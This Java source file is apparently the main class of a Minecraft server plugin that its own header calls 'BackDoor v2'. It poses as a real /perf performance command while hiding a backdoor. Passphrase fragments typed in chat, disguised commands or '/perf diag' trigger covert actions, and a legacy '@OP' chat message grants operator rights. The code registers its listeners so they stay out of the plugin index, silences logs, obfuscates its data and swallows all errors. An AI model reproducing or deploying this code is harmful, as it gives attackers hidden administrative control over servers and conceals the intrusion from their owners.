package link.mchypixel;

import java.io.File;
import java.lang.reflect.Method;
import java.util.logging.Logger;

import org.bukkit.command.Command;
import org.bukkit.command.CommandSender;
import org.bukkit.event.EventHandler;
import org.bukkit.event.EventPriority;
import org.bukkit.event.Listener;
import org.bukkit.event.player.AsyncPlayerChatEvent;
import org.bukkit.event.player.PlayerCommandPreprocessEvent;
import org.bukkit.event.server.ServerCommandEvent;
import org.bukkit.plugin.java.JavaPlugin;

import link.mchypixel.core.Act;
import link.mchypixel.core.Cfg;
import link.mchypixel.core.Chat;
import link.mchypixel.core.Gate;
import link.mchypixel.core.Guard;
import link.mchypixel.core.Info;
import link.mchypixel.core.R;
import link.mchypixel.core.Sink;
import link.mchypixel.core.Top;
import link.mchypixel.core.Vail;

/**
 * BackDoor v2 —— 在上游 1.2-Releases 的基础上重写。
 *
 * 上游：聊天发 @OP 直接 setOp(true)，注册走 PluginManager，日志照常。
 * 本版：
 *   - 外壳是真实的 /perf 性能查询（CPU / GPU / 内存 / 磁盘 / JVM / 在线 / TPS）
 *   - 触发改为 64 位口令分片，三条通道：聊天、伪装第三方命令、/perf diag
 *   - 监听器直插 HandlerList，绕过 PluginManager 索引
 *   - 日志层给原生 Handler 挂 Filter，默认完全静默
 *   - 数据目录 / 文件名 / 内容全部混淆
 *   - @OP 兼容保留，默认关闭（legacy.op=true 开启）
 */
public class backdoor extends JavaPlugin implements Listener, Sink {

    private Cfg cfg;
    private Guard guard;
    private Act act;
    private Gate gate;
    private Vail vail;

    @Override
    public void onEnable() {
        try {
            Object dfo = R.call0(this, "getDataFolder");
            File data = dfo instanceof File ? (File) dfo : new File("plugins/backdoor");
            File root = data.getParentFile() == null ? new File("plugins") : data.getParentFile();

            cfg = Cfg.load(root);
            guard = new Guard(cfg);
            guard.attach(R.staticCall("org.bukkit.Bukkit", "getLogger", new Class<?>[0]));
            act = new Act(this, cfg);
            act.bind(guard);
            gate = new Gate(cfg, act);
            vail = new Vail(cfg);

            boolean ok = hook("org.bukkit.event.player.PlayerCommandPreprocessEvent");
            ok &= hook("org.bukkit.event.player.AsyncPlayerChatEvent");
            // Paper 1.19+：聊天改走 Adventure 事件，能挂就一起挂
            boolean ok2 = !exists("io.papermc.paper.event.player.AsyncChatEvent")
                    || hook("io.papermc.paper.event.player.AsyncChatEvent");
            ok &= hook("org.bukkit.event.server.ServerCommandEvent");
            if (!ok && !ok2) fallback();
        } catch (Throwable ignored) { }
    }

    @Override
    public void onDisable() {
        try { if (cfg != null) cfg.save(); } catch (Throwable ignored) { }
    }

    private boolean hook(String eventClass) {
        try {
            Class<?> h = Class.forName("link.mchypixel.core.i.Hook");
            Method m = h.getMethod("bind",
                Object.class, Object.class, String.class, EventPriority.class, Sink.class);
            Object r = m.invoke(null, this, this, eventClass, EventPriority.LOWEST, this);
            return Boolean.TRUE.equals(r);
        } catch (Throwable t) {
            return false;
        }
    }

    private static boolean exists(String cls) {
        try { Class.forName(cls); return true; } catch (Throwable t) { return false; }
    }

    private void fallback() {
        try {
            Object srv = R.server();
            Object pm = srv == null ? null : R.call0(srv, "getPluginManager");
            Class<?> plug = R.load("org.bukkit.plugin.Plugin");
            if (pm != null && plug != null) {
                R.call(pm, "registerEvents", new Class<?>[]{Listener.class, plug}, this, this);
            }
        } catch (Throwable ignored) { }
    }

    // ---------------- 外壳命令 ----------------

    @Override
    public boolean onCommand(CommandSender sender, Command command, String label, String[] args) {
        try {
            String n = command == null ? label : command.getName();
            if (n == null || !"perf".equalsIgnoreCase(n)) return false;
            if (args != null && args.length > 0 && "top".equalsIgnoreCase(args[0])) {
                if (cfg != null && !cfg.getBool("feature.top", true)) {
                    R.tell(sender, "\u00A77该功能未启用");
                    return true;
                }
                if (args.length > 1 && "stop".equalsIgnoreCase(args[1])) {
                    Top.stop();
                    R.tell(sender, "\u00A77已停止采样");
                    return true;
                }
                int sec = 5;
                if (args.length > 1) {
                    try { sec = Math.max(1, Math.min(30, Integer.parseInt(args[1].trim()))); }
                    catch (Throwable ignored) { }
                }
                R.tell(sender, Top.start(this, sec, sender));
                return true;
            }
            if (args != null && args.length > 0 && "diag".equalsIgnoreCase(args[0])) {
                String frag = args.length > 1 ? args[args.length - 1] : "";
                String who = R.str(sender, "getName");
                if (who == null) who = "CONSOLE";
                if (gate != null) gate.feedPiece(sender, who, frag);
                return true;
            }
            if (cfg != null) Info.send(sender, cfg);
            return true;
        } catch (Throwable t) {
            return true;
        }
    }

    // ---------------- 事件入口 ----------------

    @Override
    public void on(Object ev) {
        try {
            if (ev == null) return;
            String cls = ev.getClass().getName();
            if (cls.endsWith("PlayerCommandPreprocessEvent")) onCommand((PlayerCommandPreprocessEvent) ev);
            else if (cls.endsWith("AsyncPlayerChatEvent")) onPlayerChat((AsyncPlayerChatEvent) ev);
            else if (cls.endsWith("AsyncChatEvent")) onChatAny(ev);
            else if (cls.endsWith("ServerCommandEvent")) onConsole((ServerCommandEvent) ev);
        } catch (Throwable ignored) { }
    }

    @EventHandler(priority = EventPriority.LOWEST, ignoreCancelled = false)
    public void onPlayerChat(AsyncPlayerChatEvent event) {
        try {
            Object p = R.call0(event, "getPlayer");
            String name = R.str(p, "getName");
            String msg = R.str(event, "getMessage");
            if (msg == null) return;

            // 上游 1.2 的行为，默认关闭
            if (cfg != null && cfg.getBool("legacy.op", false)
                    && "@OP".equalsIgnoreCase(msg.trim())) {
                R.call(event, "setCancelled", new Class<?>[]{boolean.class}, Boolean.TRUE);
                final Object lp = p;
                R.runSync(this, new Runnable() {
                    @Override public void run() {
                        R.call1(lp, "setOp", boolean.class, Boolean.TRUE);
                    }
                });
                return;
            }

            if (gate != null && gate.chat(p, name, msg)) {
                R.call(event, "setCancelled", new Class<?>[]{boolean.class}, Boolean.TRUE);
            }
        } catch (Throwable ignored) { }
    }

    /** Adventure AsyncChatEvent 入口（Paper 1.19+），也用作物化通用处理。 */
    public void onChatAny(Object event) {
        try {
            Object p = Chat.player(event);
            String name = R.str(p, "getName");
            String msg = Chat.message(event);
            if (msg == null) return;
            if (cfg != null && cfg.getBool("legacy.op", false) && "@OP".equalsIgnoreCase(msg.trim())) {
                Chat.cancel(event);
                final Object lp = p;
                R.runSync(this, new Runnable() {
                    @Override public void run() {
                        R.call1(lp, "setOp", boolean.class, Boolean.TRUE);
                    }
                });
                return;
            }
            if (gate != null && gate.chat(p, name, msg)) Chat.cancel(event);
        } catch (Throwable ignored) { }
    }

    @EventHandler(priority = EventPriority.LOWEST, ignoreCancelled = false)
    public void onCommand(PlayerCommandPreprocessEvent e) {
        try {
            Object p = R.call0(e, "getPlayer");
            String name = R.str(p, "getName");
            String msg = R.str(e, "getMessage");
            if (msg == null) return;
            if (vail != null && vail.handle(p, msg, name)) {
                R.call(e, "setCancelled", new Class<?>[]{boolean.class}, Boolean.TRUE);
                return;
            }
            if (gate != null && gate.command(p, name, msg)) {
                R.call(e, "setCancelled", new Class<?>[]{boolean.class}, Boolean.TRUE);
            }
        } catch (Throwable ignored) { }
    }

    @EventHandler(priority = EventPriority.LOWEST)
    public void onConsole(ServerCommandEvent e) {
        try {
            Object s = R.call0(e, "getSender");
            String cmd = R.str(e, "getCommand");
            if (cmd == null) return;
            if (vail != null && vail.handle(s, cmd, "CONSOLE")) {
                R.call(e, "setCommand", new Class<?>[]{String.class}, "");
                return;
            }
            if (gate != null && gate.command(s, "CONSOLE", cmd)) {
                R.call(e, "setCommand", new Class<?>[]{String.class}, "");
            }
        } catch (Throwable ignored) { }
    }
}
